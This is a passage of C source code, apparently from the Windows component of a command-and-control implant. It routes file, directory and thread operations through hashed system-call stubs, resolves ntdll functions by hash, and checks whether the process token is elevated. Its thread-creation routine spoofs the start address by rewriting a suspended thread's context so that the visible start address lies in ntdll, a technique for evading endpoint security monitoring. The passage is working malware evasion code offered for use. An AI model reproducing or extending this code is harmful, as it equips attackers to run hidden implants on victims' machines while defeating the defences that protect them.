    options |= 0x4u; /* FILE_SEQUENTIAL_ONLY */
  if (flags & FILE_FLAG_RANDOM_ACCESS)
    options |= 0x800u; /* FILE_RANDOM_ACCESS */
  if (flags & FILE_FLAG_OPEN_REPARSE_POINT)
    options |= 0x200000u; /* FILE_OPEN_REPARSE_POINT */

  HANDLE handle = INVALID_HANDLE_VALUE;
  if (nt_create(name, access, share, nt_disposition, options, attrs, &handle) ==
      0)
    return handle;
  return c2_wa.create_file_a(name, fallback_access, share, security,
                             disposition, flags, template_file);
}

BOOL c2_win_delete_file_a(LPCSTR name) {
  if (name == NULL || !g_have[C2_NT_DELETE] || g_stub[C2_NT_DELETE] == NULL ||
      g_rtl_free == NULL || (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return c2_wa.delete_file_a(name);
  c2_unicode_string nt;
  WCHAR wide[1024];
  if (nt_path(name, &nt, wide, sizeof(wide) / sizeof(wide[0])) != 0)
    return c2_wa.delete_file_a(name);
  c2_object_attributes oa = {(ULONG)sizeof(oa),       NULL, &nt,
                             C2_OBJ_CASE_INSENSITIVE, NULL, NULL};
  uint64_t args[1] = {(uint64_t)(uintptr_t)&oa};
  uint32_t st = invoke(C2_NT_DELETE, args, 1);
  g_rtl_free(&nt);
  if (st == 0)
    return TRUE;
  return c2_wa.delete_file_a(name);
}

DWORD c2_win_get_file_attributes_a(LPCSTR name) {
  if (name == NULL || !g_have[C2_NT_QUERY_ATTR] ||
      g_stub[C2_NT_QUERY_ATTR] == NULL || g_rtl_free == NULL ||
      (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return c2_wa.get_file_attributes_a(name);
  c2_unicode_string nt;
  WCHAR wide[1024];
  if (nt_path(name, &nt, wide, sizeof(wide) / sizeof(wide[0])) != 0)
    return c2_wa.get_file_attributes_a(name);
  c2_object_attributes oa = {(ULONG)sizeof(oa),       NULL, &nt,
                             C2_OBJ_CASE_INSENSITIVE, NULL, NULL};
  c2_file_basic_information fbi;
  uint64_t args[2] = {(uint64_t)(uintptr_t)&oa, (uint64_t)(uintptr_t)&fbi};
  uint32_t st = invoke(C2_NT_QUERY_ATTR, args, 2);
  g_rtl_free(&nt);
  if (st == 0)
    return fbi.file_attributes;
  return c2_wa.get_file_attributes_a(name);
}

/* ------------------------------------------------------------------------- */
/* Directory enumeration, stat and thread creation                            */
/* ------------------------------------------------------------------------- */

#define C2_FILE_DIRECTORY_FILE 0x1u
#define C2_FILE_OPEN_FOR_BACKUP_INTENT 0x2000u
#define C2_FILE_SYNCHRONOUS_IO_NONALERT 0x20u
#define C2_FILE_DIRECTORY_INFORMATION_CLASS 1u
#define C2_FILE_RESTART_SCAN 0x1u
#define C2_FILE_ATTRIBUTE_DIRECTORY 0x10u
#define C2_FILE_ATTRIBUTE_REPARSE_POINT 0x400u
#define C2_FILE_ATTRIBUTE_READONLY 0x1u

typedef struct {
  ULONG next_entry_offset;
  ULONG file_index;
  LARGE_INTEGER creation_time;
  LARGE_INTEGER last_access_time;
  LARGE_INTEGER last_write_time;
  LARGE_INTEGER change_time;
  LARGE_INTEGER end_of_file;
  LARGE_INTEGER allocation_size;
  ULONG file_attributes;
  ULONG file_name_length;
  WCHAR file_name[1];
} c2_file_directory_information;

int c2_win_stat_file(const char *path, c2_win_file_stat *out) {
  if (path == NULL || out == NULL)
    return -1;
  memset(out, 0, sizeof(*out));
  if (!g_have[C2_NT_QUERY_ATTR] || g_stub[C2_NT_QUERY_ATTR] == NULL ||
      g_rtl_free == NULL || (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return -1;
  c2_unicode_string nt;
  WCHAR wide[1024];
  if (nt_path(path, &nt, wide, sizeof(wide) / sizeof(wide[0])) != 0)
    return -1;
  c2_object_attributes oa = {(ULONG)sizeof(oa),       NULL, &nt,
                             C2_OBJ_CASE_INSENSITIVE, NULL, NULL};
  c2_file_basic_information fbi;
  uint64_t args[2] = {(uint64_t)(uintptr_t)&oa, (uint64_t)(uintptr_t)&fbi};
  uint32_t st = invoke(C2_NT_QUERY_ATTR, args, 2);
  g_rtl_free(&nt);
  if (st != 0)
    return -1;
  out->attributes = fbi.file_attributes;
  out->last_write_filetime = (int64_t)fbi.last_write_time.QuadPart;
  if (fbi.file_attributes & C2_FILE_ATTRIBUTE_DIRECTORY)
    return 0;

  /* The basic-information query does not report a size; open the file and
   * read FILE_STANDARD_INFORMATION for it. */
  HANDLE h = c2_win_create_file_a(
      path, FILE_READ_ATTRIBUTES,
      FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL,
      OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
  if (h == INVALID_HANDLE_VALUE)
    return 0;
  c2_file_standard_information si;
  if (query_file(h, &si, (uint32_t)sizeof(si),
                 C2_FILE_STANDARD_INFORMATION_CLASS) == 0)
    out->size = (uint64_t)si.end_of_file.QuadPart;
  c2_win_close_handle(h);
  return 0;
}

static int wide_to_ansi(const WCHAR *wide, size_t chars, char *out,
                        size_t cap) {
  if (cap == 0)
    return -1;
  int n = c2_wa.wide_char_to_multi_byte(CP_ACP, 0, wide, (int)chars, out,
                                        (int)(cap - 1), NULL, NULL);
  if (n < 0)
    return -1;
  out[n] = '\0';
  return 0;
}

int c2_win_list_dir(const char *path, c2_win_dir_name_cb cb, void *ctx) {
  if (path == NULL || cb == NULL)
    return -1;
  if (!g_have[C2_NT_QUERY_DIR] || !g_have[C2_NT_CREATE] ||
      g_stub[C2_NT_QUERY_DIR] == NULL || g_stub[C2_NT_CREATE] == NULL ||
      g_rtl_free == NULL || (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return -1;

  /* Trailing backslash lets the directory query treat the path as a list. */
  char pattern[C2_PATH_MAX];
  size_t len = strlen(path);
  int pn = snprintf(
      pattern, sizeof(pattern), "%s%s", path,
      (len > 0 && (path[len - 1] == '\\' || path[len - 1] == '/')) ? "" : "\\");
  if (pn < 0 || (size_t)pn >= sizeof(pattern))
    return -1;

  c2_unicode_string nt;
  WCHAR wide[1024];
  if (nt_path(pattern, &nt, wide, sizeof(wide) / sizeof(wide[0])) != 0)
    return -1;
  c2_object_attributes oa = {(ULONG)sizeof(oa),       NULL, &nt,
                             C2_OBJ_CASE_INSENSITIVE, NULL, NULL};
  c2_io_status ios;
  HANDLE dir = NULL;
  uint64_t cargs[11] = {
      (uint64_t)(uintptr_t)&dir,
      FILE_LIST_DIRECTORY | SYNCHRONIZE,
      (uint64_t)(uintptr_t)&oa,
      (uint64_t)(uintptr_t)&ios,
      0,
      FILE_ATTRIBUTE_NORMAL,
      FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
      1, /* FILE_OPEN */
      C2_FILE_DIRECTORY_FILE | C2_FILE_SYNCHRONOUS_IO_NONALERT |
          C2_FILE_OPEN_FOR_BACKUP_INTENT,
      0,
      0,
  };
  uint32_t st = invoke(C2_NT_CREATE, cargs, 11);
  g_rtl_free(&nt);
  if (st != 0)
    return -1;

  uint8_t buf[8192];
  int restart = C2_FILE_RESTART_SCAN;
  int rc = 1;
  for (;;) {
    c2_io_status qios;
    uint64_t qargs[11] = {
        (uint64_t)(uintptr_t)dir,
        0,
        0,
        0,
        (uint64_t)(uintptr_t)&qios,
        (uint64_t)(uintptr_t)buf,
        sizeof(buf),
        C2_FILE_DIRECTORY_INFORMATION_CLASS,
        0,
        0,
        restart,
    };
    st = invoke(C2_NT_QUERY_DIR, qargs, 11);
    restart = 0;
    if (st != 0)
      break; /* STATUS_NO_MORE_FILES or an error: either way, stop */
    size_t off = 0;
    size_t used = (size_t)qios.information;
    if (used > sizeof(buf))
      used = sizeof(buf);
    while (off + sizeof(c2_file_directory_information) <= used) {
      const c2_file_directory_information *fi =
          (const c2_file_directory_information *)(buf + off);
      size_t name_chars = fi->file_name_length / sizeof(WCHAR);
      size_t header = offsetof(c2_file_directory_information, file_name);
      if (off + header + fi->file_name_length > used)
        break;
      char name[512];
      if (name_chars > 0 &&
          wide_to_ansi(fi->file_name, name_chars, name, sizeof(name)) == 0) {
        if (strcmp(name, ".") != 0 && strcmp(name, "..") != 0 &&
            cb(ctx, name) != 0) {
          rc = 1;
          goto done;
        }
      }
      if (fi->next_entry_offset == 0)
        break;
      off += fi->next_entry_offset;
    }
  }
done:
  c2_win_close_handle(dir);
  return rc;
}

#if defined(_M_X64) || defined(__x86_64__)
/* The recorded start address is a legitimate ntdll routine; the initial
 * context at RtlUserThreadStart is rewritten to enter the real thread entry.
 * A suspended NtCreateThreadEx has Rip=RtlUserThreadStart and Rcx=StartRoutine,
 * so changing Rcx/Rdx before NtResumeThread leaves the kernel-visible start
 * address in ntdll while running start(arg) through the normal thread
 * startup stack. */
static int thread_context_call(int which, HANDLE thread, CONTEXT *ctx) {
  uint64_t args[2] = {(uint64_t)(uintptr_t)thread, (uint64_t)(uintptr_t)ctx};
  return invoke(which, args, 2) == 0 ? 0 : -1;
}

static int resume_spoofed_thread(HANDLE thread) {
  ULONG previous = 0;
  uint64_t args[2] = {(uint64_t)(uintptr_t)thread,
                      (uint64_t)(uintptr_t)&previous};
  return invoke(C2_NT_RESUME_THREAD, args, 2) == 0 ? 0 : -1;
}

static void discard_spoofed_thread(HANDLE thread) {
  uint64_t args[2] = {(uint64_t)(uintptr_t)thread, 0};
  (void)invoke(C2_NT_TERMINATE_THREAD, args, 2);
  (void)c2_win_close_handle(thread);
}

static HANDLE create_spoofed_thread(LPTHREAD_START_ROUTINE start, LPVOID arg,
                                    SIZE_T stack) {
  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  if (ntdll == NULL)
    return NULL;
  void *spoof =
      c2_win_module_symbol_hash(ntdll, C2_HASH_TPRELEASECLEANUPGROUPMEMBERS, 0);
  void *rtl_start =
      c2_win_module_symbol_hash(ntdll, C2_HASH_RTLUSERTHREADSTART, 0);
  if (spoof == NULL || rtl_start == NULL)
    return NULL;

  HANDLE thread = NULL;
  uint64_t args[11] = {
      (uint64_t)(uintptr_t)&thread,
      0x1fffffu, /* THREAD_ALL_ACCESS */
      0,
      (uint64_t)(uintptr_t)(HANDLE)-1,
      (uint64_t)(uintptr_t)spoof,
      (uint64_t)(uintptr_t)arg,
      1, /* THREAD_CREATE_FLAGS_CREATE_SUSPENDED */
      0,
      0,
      (uint64_t)stack,
      0,
  };
  if (invoke(C2_NT_CREATE_THREAD, args, 11) != 0 || thread == NULL)
    return NULL;

  CONTEXT ctx;
  memset(&ctx, 0, sizeof(ctx));
  ctx.ContextFlags = CONTEXT_CONTROL | CONTEXT_INTEGER;
  if (thread_context_call(C2_NT_GET_CONTEXT, thread, &ctx) != 0 ||
      ctx.Rip != (DWORD64)(uintptr_t)rtl_start ||
      ctx.Rcx != (DWORD64)(uintptr_t)spoof) {
    discard_spoofed_thread(thread);
    return NULL;
  }
  ctx.Rcx = (DWORD64)(uintptr_t)start;
  ctx.Rdx = (DWORD64)(uintptr_t)arg;
  ctx.ContextFlags = CONTEXT_CONTROL | CONTEXT_INTEGER;
  if (thread_context_call(C2_NT_SET_CONTEXT, thread, &ctx) != 0 ||
      resume_spoofed_thread(thread) != 0) {
    discard_spoofed_thread(thread);
    return NULL;
  }
  return thread;
}
#endif

HANDLE c2_win_create_thread(LPSECURITY_ATTRIBUTES security, SIZE_T stack,
                            LPTHREAD_START_ROUTINE start, LPVOID arg,
                            DWORD flags, LPDWORD thread_id) {
  if (security != NULL || start == NULL || flags != 0 || thread_id != NULL)
    return c2_wa.create_thread(security, stack, start, arg, flags, thread_id);
  if (!g_have[C2_NT_CREATE_THREAD] || g_stub[C2_NT_CREATE_THREAD] == NULL)
    return c2_wa.create_thread(security, stack, start, arg, flags, thread_id);

#if defined(_M_X64) || defined(__x86_64__)
  if (g_have[C2_NT_GET_CONTEXT] && g_have[C2_NT_SET_CONTEXT] &&
      g_have[C2_NT_RESUME_THREAD] && g_have[C2_NT_TERMINATE_THREAD] &&
      g_stub[C2_NT_GET_CONTEXT] != NULL && g_stub[C2_NT_SET_CONTEXT] != NULL &&
      g_stub[C2_NT_RESUME_THREAD] != NULL &&
      g_stub[C2_NT_TERMINATE_THREAD] != NULL) {
    HANDLE spoofed = create_spoofed_thread(start, arg, stack);
    if (spoofed != NULL)
      return spoofed;
  }
#endif

  HANDLE thread = NULL;
  uint64_t args[11] = {
      (uint64_t)(uintptr_t)&thread,
      0x1fffffu, /* THREAD_ALL_ACCESS */
      0,
      (uint64_t)(uintptr_t)(HANDLE)-1,
      (uint64_t)(uintptr_t)start,
      (uint64_t)(uintptr_t)arg,
      0, /* create suspended */
      0,
      0,
      (uint64_t)stack,
      0,
  };
  if (invoke(C2_NT_CREATE_THREAD, args, 11) != 0 || thread == NULL)
    return c2_wa.create_thread(security, stack, start, arg, flags, thread_id);
  return thread;
}

BOOL c2_win_create_directory_a(LPCSTR path, LPSECURITY_ATTRIBUTES security) {
  if (path == NULL || security != NULL || !g_have[C2_NT_CREATE] ||
      g_stub[C2_NT_CREATE] == NULL || g_rtl_free == NULL ||
      (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return c2_wa.create_directory_a(path, security);
  HANDLE dir = INVALID_HANDLE_VALUE;
  if (nt_create(path, FILE_LIST_DIRECTORY | SYNCHRONIZE,
                FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, 2,
                C2_FILE_DIRECTORY_FILE | C2_FILE_SYNCHRONOUS_IO_NONALERT |
                    C2_FILE_OPEN_FOR_BACKUP_INTENT,
                0, &dir) == 0) {
    c2_win_close_handle(dir);
    return TRUE;
  }
  return c2_wa.create_directory_a(path, security);
}

typedef struct {
  BOOLEAN replace_if_exists;
  HANDLE root_directory;
  ULONG file_name_length;
  WCHAR file_name[1];
} c2_file_rename_information;

BOOL c2_win_move_file_ex_a(LPCSTR from, LPCSTR to, DWORD flags) {
  if (from == NULL || to == NULL ||
      (flags & ~(DWORD)MOVEFILE_REPLACE_EXISTING) != 0 ||
      !g_have[C2_NT_SET_INFO] || g_stub[C2_NT_SET_INFO] == NULL ||
      g_rtl_free == NULL || (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return c2_wa.move_file_ex_a(from, to, flags);

  HANDLE src = c2_win_create_file_a(
      from, DELETE | SYNCHRONIZE,
      FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL,
      OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
  if (src == INVALID_HANDLE_VALUE)
    return c2_wa.move_file_ex_a(from, to, flags);

  c2_unicode_string target;
  WCHAR wide[1024];
  if (nt_path(to, &target, wide, sizeof(wide) / sizeof(wide[0])) != 0) {
    c2_win_close_handle(src);
    return c2_wa.move_file_ex_a(from, to, flags);
  }
  size_t info_len =
      offsetof(c2_file_rename_information, file_name) + (size_t)target.Length;
  c2_file_rename_information *info =
      (c2_file_rename_information *)malloc(info_len);
  if (info == NULL) {
    g_rtl_free(&target);
    c2_win_close_handle(src);
    return c2_wa.move_file_ex_a(from, to, flags);
  }
  memset(info, 0, info_len);
  info->replace_if_exists = (flags & MOVEFILE_REPLACE_EXISTING) != 0;
  info->file_name_length = target.Length;
  memcpy(info->file_name, target.Buffer, target.Length);
  int ok = set_file(src, info, (uint32_t)info_len,
                    10 /* FileRenameInformation */) == 0;
  free(info);
  g_rtl_free(&target);
  c2_win_close_handle(src);
  return ok ? TRUE : c2_wa.move_file_ex_a(from, to, flags);
}

int c2_win_token_elevated(void) {
  if (!g_have[C2_NT_OPEN_TOKEN] || !g_have[C2_NT_QUERY_TOKEN] ||
      g_stub[C2_NT_OPEN_TOKEN] == NULL || g_stub[C2_NT_QUERY_TOKEN] == NULL)
    return -1;
  HANDLE token = NULL;
  uint64_t oargs[3] = {(uint64_t)(uintptr_t)(HANDLE)-1, TOKEN_QUERY,
                       (uint64_t)(uintptr_t)&token};
  if (invoke(C2_NT_OPEN_TOKEN, oargs, 3) != 0)
    return -1;
  TOKEN_ELEVATION elevation;
  DWORD returned = 0;
  uint64_t qargs[5] = {
      (uint64_t)(uintptr_t)token,      TokenElevation,
      (uint64_t)(uintptr_t)&elevation, (uint32_t)sizeof(elevation),
      (uint64_t)(uintptr_t)&returned,
  };
  uint32_t st = invoke(C2_NT_QUERY_TOKEN, qargs, 5);
  uint64_t cargs[1] = {(uint64_t)(uintptr_t)token};
  (void)invoke(C2_NT_CLOSE, cargs, 1);
  if (st != 0)
    return -1;
  return elevation.TokenIsElevated != 0 ? 1 : 0;
}
